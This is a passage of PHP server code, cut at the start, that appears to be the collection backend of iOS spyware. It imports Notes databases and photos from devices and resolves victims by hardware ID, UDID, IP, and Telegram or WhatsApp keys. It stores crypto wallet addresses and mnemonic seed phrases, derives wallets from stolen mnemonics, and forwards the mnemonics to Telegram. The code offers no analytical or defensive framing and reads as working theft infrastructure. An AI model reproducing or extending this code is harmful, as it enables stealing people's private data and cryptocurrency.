        $notes = CorunaParse::parseNoteStore($db);
        if ($notes !== []) {
            self::upsertNotes($pdo, (int) $device['id'], ['notes' => $notes]);
        }
    }

    /** @return bool 从 db_files 解析出笔记 */
    private static function ingestNbDbFiles(PDO $pdo, int $deviceId, string $uuid, array $decoded): bool
    {
        $files = $decoded['db_files'] ?? [];
        if (!is_array($files) || $files === []) {
            return false;
        }
        $stage = self::memoStageDir($uuid);
        $wrote = false;
        foreach ($files as $f) {
            if (!is_array($f)) {
                continue;
            }
            $name = basename(str_replace('\\', '/', (string) ($f['name'] ?? '')));
            if (!preg_match('/^(NoteStore|notes)\.sqlite(-wal|-shm)?$/i', $name)) {
                continue;
            }
            $bin = base64_decode((string) ($f['data'] ?? ''), true);
            if ($bin === false || $bin === '') {
                continue;
            }
            file_put_contents($stage . '/' . $name, $bin);
            $wrote = true;
        }
        if (!$wrote) {
            return false;
        }
        $db = $stage . '/NoteStore.sqlite';
        if (!is_file($db)) {
            $db = $stage . '/notes.sqlite';
        }
        if (!is_file($db)) {
            return false;
        }
        $notes = CorunaParse::parseNoteStore($db);
        if ($notes === []) {
            return false;
        }
        self::upsertNotes($pdo, $deviceId, ['notes' => $notes]);
        return true;
    }

    private static function memoStageDir(string $uuid): string
    {
        $uuid = preg_replace('/[^A-F0-9]/', '', strtoupper($uuid)) ?: 'unknown';
        $root = defined('NB_DIR') ? NB_DIR : sys_get_temp_dir();
        $dir = rtrim($root, '/') . '/' . $uuid;
        if (!is_dir($dir)) {
            mkdir($dir, 0755, true);
        }
        return $dir;
    }

    private static function assembleResultChunks(array $decoded, string $filename, string $bytes): string
    {
        $total = (int) ($decoded['total_chunks'] ?? 0);
        $idx = $decoded['chunk_index'] ?? null;
        if ($idx === null || $idx === '' || $total <= 1) {
            return $bytes;
        }
        $root = defined('PHOTO_DIR') ? PHOTO_DIR : sys_get_temp_dir();
        $dir = rtrim($root, '/') . '/_chunks/'
            . preg_replace('/[^A-Za-z0-9._-]/', '_', (string) ($decoded['command_id'] ?? 'x'))
            . '/' . preg_replace('/[^A-Za-z0-9._-]/', '_', basename($filename));
        if (!is_dir($dir)) {
            mkdir($dir, 0755, true);
        }
        file_put_contents($dir . '/' . (int) $idx, $bytes);
        $parts = [];
        for ($i = 0; $i < $total; $i++) {
            $p = $dir . '/' . $i;
            if (!is_file($p)) {
                return '';
            }
            $parts[] = (string) file_get_contents($p);
        }
        $full = implode('', $parts);
        foreach (glob($dir . '/*') ?: [] as $f) {
            @unlink($f);
        }
        @rmdir($dir);
        return $full;
    }

    private static function refreshCounts(PDO $pdo, int $deviceId): void
    {
        self::exec(
            $pdo,
            'UPDATE devices SET
                app_count=(SELECT COUNT(*) FROM device_apps WHERE device_id=?),
                wallet_count=(SELECT COUNT(DISTINCT CONCAT(wallet_name, CHAR(35), IFNULL(JSON_UNQUOTE(JSON_EXTRACT(extra_json,\'$.group_key\')), \'\'))) FROM device_wallets WHERE device_id=? AND source<>\'uj\'),
                photo_count=(SELECT COUNT(*) FROM device_photos WHERE device_id=?),
                note_count=(SELECT COUNT(*) FROM device_notes WHERE device_id=?),
                updated_at=?
             WHERE id=?',
            [$deviceId, $deviceId, $deviceId, $deviceId, date('Y-m-d H:i:s'), $deviceId]
        );
    }

    /** @return array<string,mixed>|null */
    private static function findByHw(PDO $pdo, array $decoded): ?array
    {
        $ids = CorunaParse::hwIds($decoded);
        if ($ids === []) {
            return null;
        }
        $conds = [];
        $args = [];
        foreach ($ids as $key => $val) {
            $conds[] = "JSON_UNQUOTE(JSON_EXTRACT(info_json, '$.{$key}')) = ?";
            $args[] = $val;
        }
        if (!empty($ids['hw'])) {
            $conds[] = "REPLACE(UPPER(JSON_UNQUOTE(JSON_EXTRACT(info_json, '$.udid'))), '-', '') LIKE ?";
            $args[] = '%' . strtoupper($ids['hw']);
        }
        $st = $pdo->prepare('SELECT * FROM devices WHERE ' . implode(' OR ', $conds) . ' LIMIT 1');
        $st->execute($args);
        $row = $st->fetch();
        return $row ?: null;
    }

    private static function later(string $a, string $b): string
    {
        if ($a === '') {
            return $b;
        }
        if ($b === '') {
            return $a;
        }
        return strtotime($a) >= strtotime($b) ? $a : $b;
    }

    private static function upsertCorunaUb(PDO $pdo, int $deviceId, array $decoded, string $source): void
    {
        $items = CorunaParse::parseUbAccounts($decoded);
        $key = self::reuseGroupKey($pdo, $deviceId, $items);
        foreach ($items as &$item) {
            if ($key !== '') {
                $item['group_key'] = $key;
            }
        }
        unset($item);
        foreach ($items as $item) {
            self::saveWallet($pdo, $deviceId, (string) $item['wallet_name'], (string) $item['address'], $item, $source);
        }
        self::channelTelegramUb($pdo, $deviceId, $items, $source);
    }

    /** @param list<array<string,mixed>> $items */
    private static function reuseGroupKey(PDO $pdo, int $deviceId, array $items): string
    {
        $name = (string) ($items[0]['wallet_name'] ?? '');
        $st = $pdo->prepare('SELECT extra_json FROM device_wallets WHERE device_id=? AND wallet_name=? AND address=? LIMIT 1');
        foreach ($items as $item) {
            $addr = (string) ($item['address'] ?? '');
            if ($name === '' || $addr === '') {
                continue;
            }
            $st->execute([$deviceId, $name, $addr]);
            $row = $st->fetch();
            if (!$row) {
                continue;
            }
            $ex = json_decode((string) $row['extra_json'], true);
            if (is_array($ex) && !empty($ex['group_key'])) {
                return (string) $ex['group_key'];
            }
        }
        return (string) ($items[0]['group_key'] ?? '');
    }

    private static function upsertCorunaUj(PDO $pdo, int $deviceId, array $decoded): void
    {
        $item = CorunaParse::parseUj($decoded);
        if ($item === null) {
            return;
        }
        $name = (string) $item['wallet_name'];
        $addr = (string) $item['address'];
        $st = $pdo->prepare('SELECT id, address, extra_json FROM device_wallets WHERE device_id=? AND wallet_name=? ORDER BY id ASC');
        $st->execute([$deviceId, $name]);
        $rows = $st->fetchAll() ?: [];
        $target = null;
        foreach ($rows as $row) {
            if ($addr !== '' && strcasecmp((string) $row['address'], $addr) === 0) {
                $target = $row;
                break;
            }
        }
        if ($target === null && count($rows) === 1) {
            $target = $rows[0];
        }
        if ($target) {
            $old = json_decode((string) $target['extra_json'], true);
            $old = is_array($old) ? $old : [];
            $merged = array_merge($old, $item);
            if ((string) $target['address'] !== '') {
                $addr = (string) $target['address'];
            }
            self::saveWallet($pdo, $deviceId, $name, $addr, $merged, 'uj');
            return;
        }
        self::saveWallet($pdo, $deviceId, $name, $addr, $item, 'uj');
    }

    private static function upsertCorunaUs(PDO $pdo, int $deviceId, array $decoded): void
    {
        $item = CorunaParse::parseUs($decoded);
        if ($item === null) {
            return;
        }
        $name = (string) $item['wallet_name'];
        $mnemonic = trim((string) ($item['mnemonic'] ?? ''));
        self::maybeSecret($pdo, $deviceId, null, $name, '', $item, 'us');
        self::channelTelegramUsLinkOnly($pdo, $deviceId, $item);
        if ($mnemonic === '') {
            return;
        }
        $secretId = self::findUsSecretId($pdo, $deviceId, $name, $mnemonic);
        if ($secretId <= 0) {
            return;
        }
        self::deriveCorunaUsSecret($pdo, $deviceId, $secretId);
    }

    private static function findUsSecretId(PDO $pdo, int $deviceId, string $walletName, string $mnemonic): int
    {
        $st = $pdo->prepare(
            'SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND mnemonic=? LIMIT 1'
        );
        $st->execute([$deviceId, $walletName, $mnemonic]);
        $id = $st->fetchColumn();
        return $id ? (int) $id : 0;
    }

    private static function deriveCorunaUsSecret(PDO $pdo, int $deviceId, int $secretId): void
    {
        $deriver = self::walletDeriverPath();
        if ($deriver === null) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'wallet_derive_us_skip',
                'reason' => 'WalletDeriver.php not found',
                'device_id' => $deviceId,
                'secret_id' => $secretId,
            ]);
            self::usTelegramFallback($pdo, $deviceId, $secretId);
            return;
        }
        require_once $deriver;
        try {
            $st = $pdo->prepare('SELECT family FROM devices WHERE id=? LIMIT 1');
            $st->execute([$deviceId]);
            $family = (string) ($st->fetchColumn() ?: 'coruna');
            $rows = \WarLib\WalletDeriver::deriveForUsSecret($pdo, $deviceId, $secretId, $family);
            if ($rows === []) {
                Logger::logRequest([
                    'time' => date('c'),
                    'type' => 'wallet_derive_us_empty',
                    'device_id' => $deviceId,
                    'secret_id' => $secretId,
                ]);
                if (self::usSecretAlreadyDerived($pdo, $secretId)) {
                    self::usTelegramFromDb($pdo, $deviceId, $secretId);
                } else {
                    self::usTelegramFallback($pdo, $deviceId, $secretId);
                }
            } else {
                Logger::logRequest([
                    'time' => date('c'),
                    'type' => 'wallet_derive_us_ok',
                    'device_id' => $deviceId,
                    'secret_id' => $secretId,
                    'wallet_rows' => count($rows),
                ]);
            }
            if (self::usSecretAlreadyDerived($pdo, $secretId)) {
                self::usTelegramFromDb($pdo, $deviceId, $secretId);
            }
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'wallet_derive_us_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
                'secret_id' => $secretId,
            ]);
            self::usTelegramFallback($pdo, $deviceId, $secretId);
        }
    }

    private static function usSecretAlreadyDerived(PDO $pdo, int $secretId): bool
    {
        $st = $pdo->prepare('SELECT extra_json FROM device_wallet_secrets WHERE id=? LIMIT 1');
        $st->execute([$secretId]);
        $ex = json_decode((string) ($st->fetchColumn() ?: ''), true);
        return is_array($ex) && !empty($ex['derived']);
    }

    private static function usTelegramFromDb(PDO $pdo, int $deviceId, int $secretId): void
    {
        $notify = __DIR__ . '/WalletTelegramNotify.php';
        if (!is_file($notify)) {
            return;
        }
        require_once $notify;
        try {
            WalletTelegramNotify::notifySecretDerivedFromDb($pdo, $deviceId, $secretId);
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'tg_notify_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
                'channel' => 'us',
            ]);
        }
    }

    private static function usTelegramFallback(PDO $pdo, int $deviceId, int $secretId): void
    {
        $notify = __DIR__ . '/WalletTelegramNotify.php';
        if (!is_file($notify)) {
            return;
        }
        require_once $notify;
        require_once __DIR__ . '/ChannelTelegramNotify.php';
        try {
            $st = $pdo->prepare(
                'SELECT wallet_name FROM device_wallet_secrets WHERE id=? AND device_id=? LIMIT 1'
            );
            $st->execute([$secretId, $deviceId]);
            $name = (string) ($st->fetchColumn() ?: '');
            $gk = ChannelTelegramNotify::linkUsToUbGroup($pdo, $deviceId, $name, $secretId);
            WalletTelegramNotify::notifyUsMnemonic($pdo, $deviceId, $secretId, $gk);
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'tg_notify_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
                'channel' => 'us',
            ]);
        }
    }

    /** @param array<string,mixed> $item */
    private static function channelTelegramUsLinkOnly(PDO $pdo, int $deviceId, array $item): void
    {
        $path = __DIR__ . '/ChannelTelegramNotify.php';
        if (!is_file($path)) {
            return;
        }
        require_once $path;
        try {
            ChannelTelegramNotify::afterUsLinkOnly($pdo, $deviceId, $item);
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'tg_notify_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
                'channel' => 'us',
            ]);
        }
    }

    /** @return array{machine:string,ios_version:string,build_version:string,hostname:string,device_name:string,extra:array<string,mixed>} */
    private static function extractInfo(array $decoded): array
    {
        return CorunaParse::extractInfo($decoded);
    }

    /** 入库统一存 data/tg_t/... 相对路径，admin 软链可直接读。 */
    private static function normalizeStoredPath(string $path): string
    {
        $path = trim(str_replace('\\', '/', $path));
        if ($path === '') {
            return '';
        }
        if (preg_match('#(?:^|/)data/((?:tg_t|wp_t|api_tg|api_wp|t|a|event|u|nb|war|beacon|result|register)/.+)$#', $path, $m)) {
            return 'data/' . $m[1];
        }
        if (preg_match('#^data/.+#', $path)) {
            return $path;
        }
        return $path;
    }

    /** Coruna 设备 UUID（lhu）；不含 unique/ecid（硬件 ID，不能当 devices.uuid）。 */
    private static function pickUuid(array $body): string
    {
        foreach (['uuid', 'deviceUUID', 'device', 'lhu', 'device_uuid'] as $key) {
            if (!empty($body[$key]) && is_string($body[$key])) {
                $n = self::normUuid($body[$key]);
                if ($n !== '') {
                    return $n;
                }
            }
        }
        if (isset($body['deviceInfo']) && is_array($body['deviceInfo'])) {
            foreach (['uuid', 'deviceUUID'] as $key) {
                if (!empty($body['deviceInfo'][$key]) && is_string($body['deviceInfo'][$key])) {
                    $n = self::normUuid($body['deviceInfo'][$key]);
                    if ($n !== '') {
                        return $n;
                    }
                }
            }
        }
        return '';
    }

    private static function resolveUuid(PDO $pdo, array $decoded, string $channel, string $ip, string $hint = ''): string
    {
        $uuid = self::normUuid($hint) ?: self::pickUuid($decoded);
        if ($uuid === '') {
            $hit = self::findByHw($pdo, $decoded);
            $uuid = $hit['uuid'] ?? '';
        }
        if ($uuid !== '' && in_array($channel, ['tg_t', 'wp_t'], true)) {
            $meta = CorunaParse::socialMeta($channel, $decoded);
            $hwKey = trim($meta['device_key']);
            if ($hwKey !== '' && self::normUuid($hwKey) === $uuid) {
                $hit = self::findByHw($pdo, $decoded) ?: self::findBySocialKey($pdo, $decoded, $channel);
                $uuid = $hit['uuid'] ?? '';
            }
        }
        if ($uuid === '' && in_array($channel, ['tg_t', 'wp_t'], true)) {
            $hit = self::findBySocialKey($pdo, $decoded, $channel);
            $uuid = $hit['uuid'] ?? '';
        }
        if ($uuid === '' && in_array($channel, ['t', 'p', 'tg_t', 'wp_t'], true)) {
            $hit = self::findByIp($pdo, $ip);
            $uuid = $hit['uuid'] ?? '';
        }
        return $uuid;
    }

    /** @return array<string,mixed>|null */
    private static function findBySocialKey(PDO $pdo, array $decoded, string $channel): ?array
    {
        $meta = CorunaParse::socialMeta($channel, $decoded);
        $key = trim($meta['device_key']);
        if ($key === '') {
            return null;
        }
        $norm = self::normUuid($key);
        $table = $channel === 'tg_t' ? 'device_telegram' : 'device_whatsapp';
        $st = $pdo->prepare("SELECT device_id FROM {$table} WHERE device_key = ? OR REPLACE(UPPER(device_key), '-', '') = ? ORDER BY id DESC LIMIT 1");
        $st->execute([$key, $norm]);
        $row = $st->fetch();
        if ($row) {
            $st2 = $pdo->prepare('SELECT * FROM devices WHERE id = ? LIMIT 1');
            $st2->execute([(int) $row['device_id']]);
            $dev = $st2->fetch();
            if ($dev && self::normUuid((string) $dev['uuid']) !== $norm) {
                return $dev;
            }
        }
        return self::findByHw($pdo, $decoded);
    }

    public static function normUuid(string $uuid): string
    {
        $u = strtoupper(preg_replace('/[^A-Fa-f0-9]/', '', $uuid) ?? '');
        return substr($u, 0, 32);
    }

    private static function displayUuid(string $hex): string
    {
        if (strlen($hex) !== 32) {
            return $hex;
        }
        return substr($hex, 0, 8) . '-' . substr($hex, 8, 4) . '-' . substr($hex, 12, 4)
            . '-' . substr($hex, 16, 4) . '-' . substr($hex, 20, 12);
    }

    private static function sqlTime(string $t): string
    {
        if ($t === '') {
            return date('Y-m-d H:i:s');
        }
        $ts = strtotime($t);
        return $ts ? date('Y-m-d H:i:s', $ts) : date('Y-m-d H:i:s');
    }

    private static function jsonEnc($data): string
    {
        return json_encode($data, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}';
    }

    /** @param list<mixed> $args */
    private static function exec(PDO $pdo, string $sql, array $args): void
    {
        $pdo->prepare($sql)->execute($args);
    }

    private static function pdo(): PDO
    {
        static $pdo = null;
        if ($pdo instanceof PDO) {
            return $pdo;
        }
        $host = defined('ADM_DB_HOST') ? ADM_DB_HOST : '127.0.0.1';
        $name = defined('ADM_DB_NAME') ? ADM_DB_NAME : '';
        $user = defined('ADM_DB_USER') ? ADM_DB_USER : '';
        $pass = defined('ADM_DB_PASS') ? ADM_DB_PASS : '';
        $port = defined('ADM_DB_PORT') ? (int) ADM_DB_PORT : 3306;
        $dsn = 'mysql:host=' . $host . ';port=' . $port . ';dbname=' . $name . ';charset=utf8mb4';
        $pdo = new PDO($dsn, $user, $pass, [
            PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
            PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
        ]);
        return $pdo;
    }
}
